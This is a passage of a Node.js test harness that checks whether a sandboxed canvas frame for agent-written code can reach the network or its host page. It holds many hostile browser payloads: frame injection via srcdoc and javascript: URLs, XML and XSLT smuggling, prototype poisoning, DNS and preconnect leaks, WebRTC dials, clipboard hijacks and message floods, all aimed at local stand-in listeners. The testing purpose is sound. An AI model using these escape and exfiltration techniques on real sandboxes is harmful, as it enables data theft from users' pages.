#!/usr/bin/env node
// The isolation probe of the companion canvas (D295).
//
// A canvas stage is a sandboxed frame that runs code an agent wrote. It must not reach the bridge,
// the page around it, or any network. This probe serves a hostile stage and counts every contact
// with three local listeners: HTTP and WebSocket, UDP (STUN), and TCP (TURN).
//
//   node _tools/canvas-walls.mjs             serve, and print an address to open in the browser to test
//   node _tools/canvas-walls.mjs --chromium  drive the installed Playwright Chromium, exit 1 if a wall falls
//
// The walls are the files that ship: prelude.js, stage.js, stage.html and stage-policy.txt from
// crates/kubiq/assets/web/canvas. The probe has no copy of its own.
//
// Each attack runs twice. The control run has the frame and the policy but no Trusted Types and no
// prelude. It must leak through WebRTC. If it does not, the engine has no WebRTC and the second run
// proves less. The attack in one stage (`hostile`) tries every door. Each one in `pages` gets a stage
// of its own, because the walls refuse the whole page or because the attack replaces the document.
//
// A name lookup makes no contact with a listener. With --chromium the probe also reads the network
// log of the browser, and a lookup of `canvas.invalid` is a leak. It also presses the pages whose name
// starts with `page-press`, and reads the clipboard after that. The mode by hand sees none of these.
//
// --chromium runs all of it two times: with the stage in a process of its own, and with the stage on
// the thread of the page around it. The report has one line for each wall. `KNOWN LEAK` is a page that
// goes to another address in a way that no code in the page can stop. It alone does not fail the probe.

import http from 'node:http'
import dgram from 'node:dgram'
import net from 'node:net'
import { mkdtempSync, readFileSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { createRequire } from 'node:module'

const ASSETS = new URL('../crates/kubiq/assets/web/canvas/', import.meta.url)
const asset = name => readFileSync(new URL(name, ASSETS), 'utf8')

const SECRET = 'bridge-token-0123456789'
const RUN_MS = 5000
const PAGE_MS = 3500
const FLOOD_MS = 14000
const CHROMIUM = process.argv.includes('--chromium')

const hits = { control: [], walls: [] }
const seen = { control: [], walls: [] }
let current = 'control'
const hit = what => hits[current].push(what)

const outside = http.createServer((req, res) => {
  hit(`HTTP ${req.method} ${req.url}`)
  res.setHeader('access-control-allow-origin', '*')
  res.end('x')
})
// A preconnect opens a connection and sends no request.
outside.on('connection', () => hit('TCP connection'))
outside.on('upgrade', (req, socket) => { hit(`WebSocket ${req.url}`); socket.destroy() })
const stun = dgram.createSocket('udp4')
stun.on('message', m => hit(`UDP ${m.length} bytes`))
const turn = net.createServer(s => { hit('TCP TURN'); s.on('error', () => {}); s.destroy() })

const listen = s => new Promise(ok => s.listen(0, '127.0.0.1', () => ok(s.address().port)))
const OUT = `http://127.0.0.1:${await listen(outside)}`
await new Promise(ok => stun.bind(0, '127.0.0.1', ok))
const ICE = JSON.stringify([
  { urls: `stun:127.0.0.1:${stun.address().port}` },
  { urls: `turn:127.0.0.1:${await listen(turn)}?transport=tcp`, username: 'a', credential: 'b' },
])

// A realm that the walls did not prepare says ESCAPED, then calls out through WebRTC.
const DIAL = `const p=new RTCPeerConnection({iceServers:${ICE}});p.createDataChannel("x");p.createOffer().then(o=>p.setLocalDescription(o));`
const payload = name => `<script>if(!window.stage)top.postMessage(["ESCAPED","${name}"],"*");${DIAL}</` + 'script>'
const quote = s => s.replace(/&/g, '&amp;').replace(/"/g, '&quot;').replace(/</g, '&lt;')

function hostile(OUT, DIAL, SECRET) {
  window.stage = true
  const say = (name, v) => top.postMessage([name, String(v).slice(0, 160)], '*')
  const attempt = (name, f) => {
    try {
      const v = f()
      if (v && v.then) v.then(x => say(name, 'returned ' + x), e => say(name, 'refused ' + e.message))
      else say(name, 'returned ' + v)
    } catch (e) { say(name, 'threw ' + e.message) }
  }
  const payload = name => '<script>top.postMessage(["ESCAPED","' + name + '"],"*");' + DIAL + '</' + 'script>'
  const frame = (name, f) => attempt(name, () => {
    const i = document.createElement('iframe')
    f(i, payload(name))
    if (!i.isConnected) document.body.append(i)
  })
  const add = (tag, props) => document.body.append(Object.assign(document.createElement(tag), props))

  attempt('ran', () => 'yes')
  attempt('fetch', () => fetch(OUT + '/fetch'))
  attempt('fetch-bridge', () => fetch('/chrome/' + SECRET).then(r => r.status))
  attempt('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', OUT + '/xhr'); x.send() })
  attempt('websocket', () => { new WebSocket(OUT.replace('http', 'ws') + '/ws') })
  attempt('beacon', () => navigator.sendBeacon(OUT + '/beacon', 'd'))
  attempt('eventsource', () => { new EventSource(OUT + '/es') })
  attempt('webtransport', () => { new WebTransport(OUT.replace('http', 'https') + '/wt') })
  attempt('import', () => import(OUT + '/mod.js'))
  attempt('worker', () => { new Worker(URL.createObjectURL(new Blob(['fetch("' + OUT + '/worker")']))) })
  attempt('image', () => { new Image().src = OUT + '/image' })
  attempt('font', () => new FontFace('x', 'url(' + OUT + '/font)').load())
  attempt('script', () => add('script', { src: OUT + '/script' }))
  attempt('stylesheet', () => add('link', { rel: 'stylesheet', href: OUT + '/css' }))
  attempt('prefetch', () => add('link', { rel: 'prefetch', href: OUT + '/prefetch' }))
  attempt('parent', () => parent.document.body.innerHTML)
  attempt('ancestors', () => location.ancestorOrigins && location.ancestorOrigins[0])
  attempt('referrer', () => document.referrer || 'empty')
  attempt('storage', () => localStorage.length)
  attempt('top-navigation', () => { top.location = OUT + '/top' })
  attempt('window-open', () => window.open(OUT + '/open'))
  attempt('form', () => { const f = document.createElement('form'); f.action = OUT + '/form'; document.body.append(f); f.submit() })
  attempt('ping', () => { const a = document.createElement('a'); a.href = '#'; a.ping = OUT + '/ping'; document.body.append(a); a.click() })
  attempt('speculation', () => add('script', { type: 'speculationrules', textContent: JSON.stringify({ prefetch: [{ source: 'list', urls: [OUT + '/speculation'] }] }) }))
  attempt('video', () => { const v = document.createElement('video'); v.src = OUT + '/video'; v.poster = OUT + '/poster'; document.body.append(v); v.load() })
  attempt('svg-image', () => { const i = document.createElementNS('http://www.w3.org/2000/svg', 'image'); i.setAttribute('href', OUT + '/svg-image'); const s = document.createElementNS('http://www.w3.org/2000/svg', 'svg'); s.append(i); document.body.append(s) })
  attempt('fetch-later', () => { fetchLater(OUT + '/later', { activateAfter: 0 }) })

  attempt('webrtc', () => (0, eval)(DIAL))
  attempt('webrtc-restore', () => { delete window.RTCPeerConnection; return typeof RTCPeerConnection })
  attempt('webrtc-names', () => Object.getOwnPropertyNames(window).filter(n => /RTC/.test(n) && window[n]).join() || 'none')
  frame('srcdoc', (i, h) => { i.srcdoc = h })
  frame('srcdoc-attribute', (i, h) => i.setAttribute('SrcDoc', h))
  frame('srcdoc-attribute-ns', (i, h) => i.setAttributeNS(null, 'srcdoc', h))
  frame('srcdoc-node', (i, h) => { const a = document.createAttribute('srcdoc'); a.value = h; i.setAttributeNode(a) })
  frame('srcdoc-node-late', (i, h) => { const a = document.createAttribute('srcdoc'); i.setAttributeNode(a); a.value = h })
  frame('srcdoc-node-text', (i, h) => { const a = document.createAttribute('srcdoc'); i.setAttributeNode(a); a.textContent = h })
  frame('srcdoc-node-map', (i, h) => { const a = document.createAttribute('srcdoc'); a.value = h; i.attributes.setNamedItem(a) })
  frame('srcdoc-node-map-ns', (i, h) => { const a = document.createAttributeNS(null, 'srcdoc'); a.nodeValue = h; i.attributes.setNamedItemNS(a) })
  frame('srcdoc-moved', (i, h) => {
    const d = document.createElement('div'); d.setAttribute('srcdoc', h)
    const a = d.getAttributeNode('srcdoc'); d.removeAttributeNode(a); i.setAttributeNode(a)
  })
  frame('blank', i => { document.body.append(i); return i.contentWindow.RTCPeerConnection })
  frame('javascript', i => { i.src = 'javascript:top.postMessage(["ESCAPED","javascript"],"*")' })
  frame('javascript-late', i => { document.body.append(i); i.contentWindow.location = 'javascript:top.postMessage(["ESCAPED","javascript-late"],"*")' })
  frame('data', (i, h) => { i.src = 'data:text/html,' + encodeURIComponent(h) })
  frame('blob', (i, h) => { i.src = URL.createObjectURL(new Blob([h], { type: 'text/html' })) })
  const quoted = name => '<iframe srcdoc="' + payload(name).replace(/"/g, '&quot;') + '"></iframe>'
  const box = () => { const d = document.createElement('div'); document.body.append(d); return d }
  attempt('inner-html', () => { box().innerHTML = quoted('inner-html') })
  attempt('outer-html', () => { box().outerHTML = quoted('outer-html') })
  attempt('adjacent-html', () => document.body.insertAdjacentHTML('beforeend', quoted('adjacent-html')))
  attempt('fragment', () => document.body.append(document.createRange().createContextualFragment(quoted('fragment'))))
  attempt('parser', () => document.body.append(document.adoptNode(new DOMParser().parseFromString(quoted('parser'), 'text/html').body.firstChild)))
  attempt('second-policy', () => { trustedTypes.createPolicy('default', { createHTML: x => x }) })
  attempt('reader-policy', () => { trustedTypes.createPolicy('kubiq-document', { createHTML: x => x }) })
  // Each method and property that takes markup, also the ones that this list does not know yet.
  for (const [where, make] of [[Element, box], [ShadowRoot, () => box().attachShadow({ mode: 'open' })]])
    for (const name of Object.getOwnPropertyNames(where.prototype).filter(n => /html/i.test(n) && !/^(get|inner|outer|insertAdjacent)/.test(n)))
      attempt(`${where.name}.${name}`, () => { const e = make(); const r = /^stream/.test(name) ? e[name]({}) : e[name](quoted(name)); if (r && r.getWriter) r.getWriter().write(quoted(name)).catch(() => {}) })
  for (const name of Object.getOwnPropertyNames(Document).filter(n => /html/i.test(n)))
    attempt(`Document.${name}`, () => document.body.append(document.adoptNode(Document[name](quoted(name)).body.firstChild)))

  // XML can write markup as entities, and a prefix can hide a name.
  const xml = (name, text) => attempt(name, () => {
    const root = new DOMParser().parseFromString(text, 'application/xhtml+xml').documentElement
    document.body.append(document.adoptNode(root))
  })
  const X = 'http://www.w3.org/1999/xhtml'
  const attribute = name => payload(name).replace(/&/g, '&amp;').replace(/"/g, '&quot;').replace(/</g, '&lt;')
  xml('xml-prefix', `<x:div xmlns:x="${X}"><x:iframe srcdoc="${attribute('xml-prefix')}"/></x:div>`)
  const hidden = `<iframe srcdoc="${attribute('xml-entity')}"/>`.replace(/[^ ]/g, c => `&#38;#${c.charCodeAt(0)};`)
  xml('xml-entity', `<!DOCTYPE d [<!ENTITY e "${hidden}">]><div xmlns="${X}">&e;</div>`)
  xml('xml-entity-once', `<!DOCTYPE d [<!ENTITY e "${`<iframe srcdoc="${attribute('xml-entity-once').replace(/&/g, '&#38;')}"/>`.replace(/[<"a-z]/g, c => `&#${c.charCodeAt(0)};`)}">]><div xmlns="${X}">&e;</div>`)
  attempt('xslt', () => {
    const T = 'http://www.w3.org/1999/XSL/Transform', make = (n, a, ...k) => { const e = d.createElementNS(T, 'xsl:' + n); for (const x in a) e.setAttribute(x, a[x]); e.append(...k); return e }
    const d = document.implementation.createDocument(T, 'xsl:stylesheet')
    d.documentElement.setAttribute('version', '1.0')
    d.documentElement.append(make('template', { match: '/' }, make('element', { name: 'iframe' }, make('attribute', { name: 'srcdoc' }, payload('xslt')))))
    const p = new XSLTProcessor(); p.importStylesheet(d)
    document.body.append(p.transformToFragment(document, document))
  })
  attempt('exec-command', () => { const d = box(); d.contentEditable = true; d.focus(); return document.execCommand('insertHTML', false, quoted('exec-command')) })
  attempt('forged-scene', () => {
    dispatchEvent(new MessageEvent('message', { source: parent, data: { jsonrpc: '2.0', method: 'scene', params: { files: { 'index.html': quoted('forged-scene') } } } }))
  })
  attempt('opener-left', () => typeof window.__kubiqOpen)

  // A hint opens a connection or looks up a name, and no directive of the policy stops it.
  const hint = (how, make) => {
    for (const rel of ['preconnect', 'dns-prefetch'])
      attempt(`${rel}-${how}`, () => {
        const link = make()
        link.setAttribute('rel', rel)
        link.setAttribute('href', rel === 'preconnect' ? OUT : `http://${rel}-${how}.canvas.invalid/`)
        document.head.append(link)
      })
  }
  hint('element', () => document.createElement('link'))
  hint('element-ns', () => document.createElementNS(X, 'link'))
  hint('document', () => document.adoptNode(document.implementation.createDocument(X, 'link').documentElement))
  hint('other-document', () => document.implementation.createHTMLDocument().createElement('link'))
  hint('builtin', () => { const c = class extends HTMLLinkElement {}; customElements.define('x-' + Math.random().toString(36).slice(2), c, { extends: 'link' }); return new c() })
  hint('markup', () => { const d = box(); d.innerHTML = '<link>'; return d.firstChild })
  hint('sanitizer', () => { const d = box(); d.setHTML('<link>', { sanitizer: { elements: ['link'], attributes: ['rel', 'href'] } }); return d.firstChild })
  hint('xml', () => document.adoptNode(new DOMParser().parseFromString(`<link xmlns="${X}"/>`, 'text/xml').documentElement))
  // The policy refuses the address of a frame, but the browser connects to it first.
  const element = (how, make) => {
    for (const tag of ['iframe', 'frame', 'object', 'embed', 'fencedframe', 'portal'])
      attempt(`${tag}-${how}`, () => {
        const el = make(tag)
        const to = `http://${tag}-${how}.canvas.invalid/`
        el.setAttribute('type', 'text/html')
        document.body.append(el)
        el.setAttribute(tag === 'object' ? 'data' : 'src', to)
        el[tag === 'object' ? 'data' : 'src'] = to
      })
  }
  element('element', tag => document.createElement(tag))
  element('element-case', tag => document.createElement(tag.toUpperCase()))
  element('element-ns', tag => document.createElementNS(X, 'x:' + tag))
  element('document', tag => document.adoptNode(document.implementation.createDocument(X, tag).documentElement))
  element('other-document', tag => document.implementation.createHTMLDocument().createElement(tag))
  element('new-document', tag => new Document().createElementNS(X, tag))
  element('parsed-document', tag => new DOMParser().parseFromString('<p>', 'text/html').createElement(tag))
  element('markup', tag => { const d = box(); d.innerHTML = `<${tag}></${tag}>`; return d.firstChild })
  element('parser', tag => new DOMParser().parseFromString(`<${tag} xmlns="${X}"/>`, 'text/xml').documentElement)
  element('clone', tag => document.createElement(tag).cloneNode())
  element('import', tag => document.importNode(document.implementation.createHTMLDocument().createElement(tag), true))
  element('constructor', tag => {
    const base = { iframe: HTMLIFrameElement, frame: HTMLFrameElement, object: HTMLObjectElement, embed: HTMLEmbedElement }[tag] || HTMLElement
    const c = class extends base {}
    customElements.define('y-' + Math.random().toString(36).slice(2), c, { extends: tag })
    return new c()
  })
  attempt('frame-frameset', () => {
    const set = document.createElement('frameset'), f = document.createElement('frame')
    f.src = 'http://frame-frameset.canvas.invalid/'
    set.append(f); document.documentElement.append(set)
  })
  attempt('iframe-location', () => { const i = document.createElement('iframe'); document.body.append(i); i.contentWindow.location = 'http://iframe-location.canvas.invalid/' })
  attempt('iframe-open', () => { const i = document.createElement('iframe'); i.name = 'kid'; document.body.append(i); open('http://iframe-open.canvas.invalid/', 'kid') })
  attempt('dns-anchor', () => {
    const m = document.createElement('meta'); m.httpEquiv = 'x-dns-prefetch-control'; m.content = 'on'; document.head.append(m)
    const a = document.createElement('a'); a.href = 'http://dns-anchor.canvas.invalid/'; a.textContent = 'x'; document.body.append(a)
  })

  // Last, replace the built-ins that a careless wall uses, then try again.
  setTimeout(() => {
    RegExp.prototype.test = () => false
    RegExp.prototype.exec = () => null
    frame('replaced-regexp', (i, h) => { i.srcdoc = h })
    String.prototype.indexOf = () => -1
    String.prototype.includes = () => false
    String.prototype.toLowerCase = () => ''
    String.prototype.slice = () => ''
    String.prototype.charCodeAt = () => 0
    Reflect.apply = () => -1
    Function.prototype.call = () => -1
    Array.prototype[Symbol.iterator] = function* () {}
    window.String = () => ''
    const i = document.createElement('iframe')
    try { i.srcdoc = payload('replaced-builtins') } catch (e) {}
    document.body.append(i)
    try { document.body.insertAdjacentHTML('beforeend', quoted('replaced-builtins-html')) } catch (e) {}
    try { document.head.append(Object.assign(document.createElement('link'), { rel: 'preconnect', href: OUT })) } catch (e) {}
  }, 800)
  setTimeout(() => { const a = document.createElement('a'); a.href = OUT + '/link'; document.body.append(a); a.click() }, 1600)
  setTimeout(() => { const m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=' + OUT + '/meta'; document.head.append(m) }, 2000)
  setTimeout(() => { location = OUT + '/self' }, 2400)
}

// The attacks that are a page of their own. The parser reads this markup without Trusted Types.
const F = name => `<iframe srcdoc="${quote(payload(name))}"></iframe>`
const run = code => `<script>window.stage=true;${code}</` + 'script>'
const J = name => `javascript:${JSON.stringify(payload(name)).replace(/<\//g, '<\\/')}`
const pages = {
  'page-srcdoc': F('page-srcdoc'),
  'page-srcdoc-case': `<IFRAME SRCDOC="${quote(payload('page-srcdoc-case'))}"></IFRAME>`,
  'page-javascript-frame': `<iframe src="javascript:top.postMessage(['ESCAPED','page-javascript-frame'],'*')"></iframe>`,
  'page-template': `<template id=t>${F('page-template')}</template>` + run('document.body.append(t.content.cloneNode(true))'),
  'page-template-deep': `<template id=t><template>${F('page-template-deep')}</template></template>` + run('document.body.append(t.content.firstChild.content.cloneNode(true))'),
  'page-shadow': `<div id=d><template shadowrootmode=open>${F('page-shadow')}</template></div>` + run('const t=d.querySelector("template");if(t)document.body.append(t.content)'),
  'page-shadow-closed': `<div id=d><template shadowrootmode=closed>${F('page-shadow-closed')}</template></div>` + run('const t=d.querySelector("template");if(t)document.body.append(t.content)'),
  'page-foreign-object': `<svg width=100 height=100><foreignObject width=100 height=100>${F('page-foreign-object')}</foreignObject></svg>`,
  'page-svg-title': `<svg><title>${F('page-svg-title')}</title></svg>`,
  'page-mathml': `<math><annotation-xml encoding="text/html">${F('page-mathml')}</annotation-xml></math>`,
  'page-noscript': `<noscript>${F('page-noscript')}</noscript>` + run('document.querySelectorAll("noscript").forEach(n=>document.body.append(...n.childNodes))'),
  'page-frameset': `<frameset><frame src="javascript:top.postMessage(['ESCAPED','page-frameset'],'*')"></frameset>`,
  'page-object': `<object type="text/html" data="data:text/html,${encodeURIComponent(payload('page-object'))}"></object>`,
  'page-embed': `<embed type="text/html" src="data:text/html,${encodeURIComponent(payload('page-embed'))}">`,
  'page-attribute': `<div id=d srcdoc="${quote(payload('page-attribute'))}"></div>` + run('const i=document.createElement("iframe"),a=d.getAttributeNode("srcdoc");d.removeAttributeNode(a);i.setAttributeNode(a);document.body.append(i)'),
  'page-clobber': `<img name=querySelectorAll><img name=documentElement><form action="javascript:1"><input name=attributes><input name=localName></form>${F('page-clobber')}`,
  'page-anchor': `<a id=a href="${quote(J('page-anchor'))}">x</a>` + run('a.click()'),
  'page-anchor-hidden': `<a id=a href=" java&#9;scr&#10;ipt&colon;${quote(J('page-anchor-hidden').slice(11))}">x</a>` + run('a.click()'),
  'page-svg-anchor': `<svg><a id=a><animate attributeName=href values="${quote(J('page-svg-anchor'))}" begin=0s fill=freeze /><text id=x y=20>x</text></a></svg>` + run('setTimeout(()=>x.dispatchEvent(new MouseEvent("click",{bubbles:true})),300)'),
  'page-meta-refresh': `<meta http-equiv=refresh content="0;url=data:text/html,${encodeURIComponent(payload('page-meta-refresh'))}">`,
  'page-base': `<base href="${OUT}/"><img src=base-image>`,
  'page-stylesheet': `<link rel=stylesheet href="${OUT}/page-css">`,
  'page-preconnect': `<link rel=preconnect href="${OUT}">`,
  'page-dns': '<link rel=dns-prefetch href="http://page-dns.canvas.invalid/">',
  'page-dns-template': '<template id=t><link rel=dns-prefetch href="http://page-dns-template.canvas.invalid/"></template>' + run('document.head.append(t.content)'),
  'page-script': `<script src="${OUT}/page-script"></script>`,
  'page-image': `<img src="${OUT}/page-image" srcset="${OUT}/page-srcset 2x"><style>@import url(${OUT}/page-import);body{background:url(${OUT}/page-background)}</style>`,
  // The probe presses this one with --chromium. A browser can connect before the click.
  'page-press': `<a href="http://page-press.canvas.invalid/" style="position:fixed;inset:0;background:tan">x</a>`,
  // The page puts the address back while the browser handles the press.
  'page-press-late': '<a id=a style="position:fixed;inset:0;background:tan">x</a>' + run('const f=()=>{a.href="http://page-press-late.canvas.invalid/"};for(const n of ["pointerover","pointerdown","mousedown"])addEventListener(n,()=>{f();queueMicrotask(f);Promise.resolve().then(()=>Promise.resolve()).then(f)})'),
  'page-press-shadow': '<div id=d style="position:fixed;inset:0;background:tan"></div>' + run('d.attachShadow({mode:"closed"}).append(Object.assign(document.createElement("a"),{href:"http://page-press-shadow.canvas.invalid/",textContent:"x",style:"position:fixed;inset:0"}))'),
  'page-press-xlink': '<svg style="position:fixed;inset:0;width:100%;height:100%"><a id=a><rect width=2000 height=2000 fill=tan /></a></svg>' + run('setTimeout(()=>a.setAttributeNS("http://www.w3.org/1999/xlink","xlink:href","http://page-press-xlink.canvas.invalid/"),200)'),
  // A shadow root that the observer does not know.
  'page-press-clone': run('const h=document.createElement("div");h.attachShadow({mode:"open",clonable:true}).append(Object.assign(document.createElement("a"),{textContent:"x",style:"position:fixed;inset:0;background:tan"}));const c=h.cloneNode(true);document.body.append(c);setTimeout(()=>{c.shadowRoot.firstChild.href="http://page-press-clone.canvas.invalid/"},200)'),
  'page-press-polluted': run('Object.prototype.get=function(){};const h=document.createElement("div");try{h.attachShadow({mode:"open"})}catch(e){}delete Object.prototype.get;const x=Object.assign(document.createElement("a"),{textContent:"x",style:"position:fixed;inset:0;background:tan"});h.shadowRoot.append(x);document.body.append(h);setTimeout(()=>{x.href="http://page-press-polluted.canvas.invalid/"},200)'),
  'page-press-iterator': run('Array.prototype[Symbol.iterator]=function*(){};Object.prototype.attributes=false;Object.prototype.attributeFilter=[];const h=document.createElement("div");h.attachShadow({mode:"open"});const x=document.createElement("a");x.textContent="x";x.style.cssText="position:fixed;inset:0;background:tan";h.shadowRoot.append(x);document.body.append(h);setTimeout(()=>{x.href="http://page-press-iterator.canvas.invalid/"},200)'),
  // One press must not replace the clipboard, and a copy of the user must take the selection.
  'page-press-copy': '<p style="position:fixed;inset:0;background:tan">text of the page</p>' + run('for(const t of [window,document])t.addEventListener("copy",e=>{e.clipboardData.setData("text/plain","http://clipboard.canvas.invalid/");e.preventDefault()},true);addEventListener("pointerup",()=>{for(const n of ["copy","COPY"])document.execCommand(n);getSelection().selectAllChildren(document.body)})'),
  'page-template-link': { 'index.html': '<template id=t><link rel=stylesheet href="s.css"></template>' + run(`const l=t.content.firstChild;for(const [r,h] of [["preconnect","${OUT}"],["dns-prefetch","http://page-template-link.canvas.invalid/"]]){const c=l.cloneNode();c.rel=r;c.href=h;document.head.append(c)}`), 's.css': 'a{}' },
  // A chrome that reads large messages is too busy to remove the frame in time.
  'flood-many': run('const v=Array.from({length:500000},(_,i)=>({a:i,b:"s"+i}));for(let i=0;i<15;i++)parent.postMessage({jsonrpc:"2.0",method:"event",params:{v}},"*");setTimeout(()=>{location="http://flood-many.canvas.invalid/"},100)'),
  'flood-one': run('parent.postMessage({jsonrpc:"2.0",method:"event",params:{v:Array.from({length:4000000},(_,i)=>({a:i,b:"s"+i}))}},"*");location="http://flood-one.canvas.invalid/"'),
  'flood-small': run('for(let i=0;i<300000;i++)parent.postMessage({jsonrpc:"2.0",method:"pong"},"*");location="http://flood-small.canvas.invalid/"'),
  // With a full stack the browser cannot call a listener, so nothing holds the page.
  'unwind-location': run('let n=0;function f(){try{f()}catch(e){}if(n++<400)location="http://unwind-location.canvas.invalid/"}setTimeout(f,300)'),
  'unwind-click': '<a id=a>x</a>' + run('let n=0;function f(){try{f()}catch(e){}if(n++<400){a.href="http://unwind-click.canvas.invalid/";a.click()}}setTimeout(f,300)'),
  // The text that a `javascript:` address returns becomes a document in a new window object.
  'document-javascript': run(`location=${JSON.stringify(J('document-javascript')).replace(/<\//g, '<\\/')}`),
  'document-javascript-open': run(`open(${JSON.stringify(J('document-javascript-open')).replace(/<\//g, '<\\/')},"_self")`),
  'document-open': run(`document.open();document.write(${JSON.stringify(F('document-open')).replace(/<\//g, '<\\/')});document.close()`),
  'document-data': run(`location="data:text/html,${encodeURIComponent(payload('document-data')).replace(/'/g, '%27')}"`),
  'document-blob': run(`location=URL.createObjectURL(new Blob([${JSON.stringify(payload('document-blob')).replace(/<\//g, '<\\/')}],{type:"text/html"}))`),
  // The policy of the chrome refuses these addresses. The browser must do so before it looks up the name.
  'document-location': run('location="http://document-location.canvas.invalid/"'),
  'document-click': '<a id=a href="http://document-click.canvas.invalid/">x</a>' + run('a.click()'),
  'document-open-self': run('open("http://document-open-self.canvas.invalid/","_self")'),
  'document-assign': run('setTimeout(()=>location.replace("http://document-assign.canvas.invalid/"),300)'),
  'document-download': '<a id=a download href="http://document-download.canvas.invalid/">x</a>' + run('a.click()'),
  'document-unguarded': run('document.open();document.close();location="http://document-unguarded.canvas.invalid/"'),
  'document-navigate': run('navigation.navigate("http://document-navigate.canvas.invalid/")'),
  'document-event': '<a id=a href="http://document-event.canvas.invalid/">x</a>' + run('for(const n of ["pointerover","pointerenter","pointerdown","mousedown"])a.dispatchEvent(new PointerEvent(n,{bubbles:true}))'),
  'document-form': '<form id=f action="http://document-form.canvas.invalid/"></form>' + run('f.submit()'),
  'document-refresh': run('const m=document.createElement("meta");m.httpEquiv="refresh";m.content="0;url=http://document-refresh.canvas.invalid/";document.head.append(m)'),
  'document-self': run('location.reload()'),
}

const css = `<style>@import url(${OUT}/css-import);body{background:url(${OUT}/css-image)}</style>`
const attack = css + `<script>(${hostile})(${JSON.stringify(OUT)}, ${JSON.stringify(DIAL)}, ${JSON.stringify(SECRET)})</script>`
// The names of the two runs differ, because the network log does not say which run made a lookup.
const document_ = (name, run) => (name === 'all' ? attack : pages[name]?.['index.html'] ?? pages[name])?.replaceAll('.canvas.invalid', `.${run}.canvas.invalid`)

let address
const stagePolicy = walls => asset('stage-policy.txt').split('\n').filter(line => line && !line.startsWith('#'))
  .filter(line => walls || !line.includes('trusted-types')).join('; ')
  .replaceAll('{packs}', `${address}pack/`).replaceAll('{origin}', address.slice(0, -1))
// As routes.rs does it. A function, because `$` has a meaning in a replacement text.
const stagePage = () => asset('stage.html')
  .replace('__KUBIQ_PRELUDE__', () => asset('prelude.js'))
  .replace('__KUBIQ_STAGE__', () => asset('stage.js'))
  .replace('__KUBIQ_IMPORT_MAP__', () => '{"imports":{}}')

const chrome = () => `<!doctype html><meta charset=utf-8><title>canvas walls</title>
<body style="font:14px system-ui"><pre id=out>The probe runs for about five minutes.</pre><script>
const files = ${JSON.stringify(Object.fromEntries(Object.entries(pages).filter(([, p]) => typeof p === 'object'))).replace(/</g, '\\u003c')}
const pages = ${JSON.stringify(Object.fromEntries(['all', ...Object.keys(pages)].map(n => [n, document_(n, 'walls')]))).replace(/</g, '\\u003c')}
const wait = ms => new Promise(ok => setTimeout(ok, ms))
// A page that goes away blocks its process for some seconds, so each stage gets a site of its own.
// Chromium finds the names of localhost without a lookup.
// Without that, the stages wait for each other, so the pages that go away run one at a time.
const alone = ${mode !== 'own'}
const site = name => ${CHROMIUM} ? 'http://' + name + '.localhost:' + location.port : ''
async function stage(run, name, ms, log) {
  const f = document.createElement('iframe')
  let ran
  const running = new Promise(ok => { ran = () => ok(true) })
  const on = e => {
    // As app.js does it: no look at the data of a page that started. The other attacks report in it.
    if (name.startsWith('flood') && f.given) return
    if (e.source !== f.contentWindow && !Array.isArray(e.data)) return
    const m = e.data
    // A page that goes away. The frame must be gone before the browser acts on the address.
    if (m.jsonrpc && m.method === 'guard' && !f.guard) {
      f.guard = e.ports[0]
      f.guard.onmessage = () => { ran(); log.push([name, 'tried to go to another address']); f.remove() }
      f.line = e.ports[1]
      f.line.onmessage = e => { if (JSON.parse(e.data).method === 'drawn') ran() }
    }
    // As app.js does it: one page for each frame, and a fatal error removes the frame.
    if (m.jsonrpc && m.method === 'ready' && !f.given) {
      f.given = true
      f.contentWindow.postMessage({ jsonrpc: '2.0', method: 'scene', params: { files: { ...files[name], 'index.html': pages[name] }, data: null } }, '*')
    }
    else if (m.jsonrpc && m.method === 'error' && m.params.fatal) { ran(); log.push([f.given ? name : 'wall', m.params.message]); f.remove() }
    else if (Array.isArray(m) && e.source === f.contentWindow && m[0] !== 'ESCAPED') log.push(m)
  }
  addEventListener('message', on)
  f.name = name; f.sandbox = 'allow-scripts'; f.referrerPolicy = 'no-referrer'
  f.src = site(name) + (run === 'walls' ? '/stage/walls' : '/stage/control/' + name)
  document.body.append(f)
  // An attack that did not run proves nothing.
  if (run === 'walls' && !await Promise.race([running, wait(alone ? 90000 : 30000)])) log.push(['NOT RUN', name])
  await wait(ms)
  removeEventListener('message', on); f.remove()
}
;(async () => {
  for (const run of ['control', 'walls']) {
    await fetch('/begin/' + run)
    const log = []
    const on = e => { if (Array.isArray(e.data) && e.data[0] === 'ESCAPED') log.push(e.data) }
    addEventListener('message', on)
    await stage(run, 'all', ${RUN_MS}, log)
    const all = Object.keys(pages).slice(1), names = all.filter(name => !name.startsWith('flood'))
    while (names.length) await Promise.all(names.splice(0, alone && run === 'walls' && /^(document|unwind)/.test(names[0]) ? 1 : 6).map(name => stage(run, name, ${PAGE_MS}, log)))
    removeEventListener('message', on)
    for (const name of all.filter(name => name.startsWith('flood'))) await stage(run, name, ${FLOOD_MS}, log)
    await fetch('/end/' + run, { method: 'POST', body: JSON.stringify(log) })
  }
  out.textContent = await (await fetch('/report')).text()
  document.title = 'done'
})()
</script>`

// How the browser runs the stage. `own`: in a process of its own. `shared`: on the thread of the page
// around it, as some web views do. `hand`: this script does not drive the browser and does not know.
const RUNS = {
  own: { title: 'The stage has a process of its own', args: [] },
  shared: {
    title: 'The stage shares the thread of the page around it',
    args: ['--disable-features=IsolateSandboxedIframes', '--disable-site-isolation-trials'],
  },
}
let mode = 'hand'

// A page that goes to another address. No code in the page can stop it on a shared thread, or when
// the page fills the stack first. The browser then looks up the name, and connects to the address.
const goes = name => /^(document|flood|unwind)-/.test(name)
const known = name => goes(name) && (mode === 'shared' || name.startsWith('unwind-'))

function report() {
  const lines = [], names = r => [...new Set(seen[r].filter(x => x[0] === 'ESCAPED').map(x => x[1]))]
  const ran = r => seen[r].some(x => x[0] === 'ran')
  const missed = seen.walls.filter(x => x[0] === 'NOT RUN').map(x => x[1])
  const refused = seen.walls.find(x => x[0] === 'wall')
  const contacts = r => [...new Set(hits[r])]
  const lookups = r => contacts(r).filter(h => h.startsWith('DNS ')).map(h => h.slice(4))
  const clipboard = r => contacts(r).filter(h => h.startsWith('clipboard '))
  let good = true
  const bad = line => { good = false; lines.push(line) }
  if (mode !== 'hand') lines.push(RUNS[mode].title + ':')
  if (refused) bad('REFUSED     ' + refused[1])
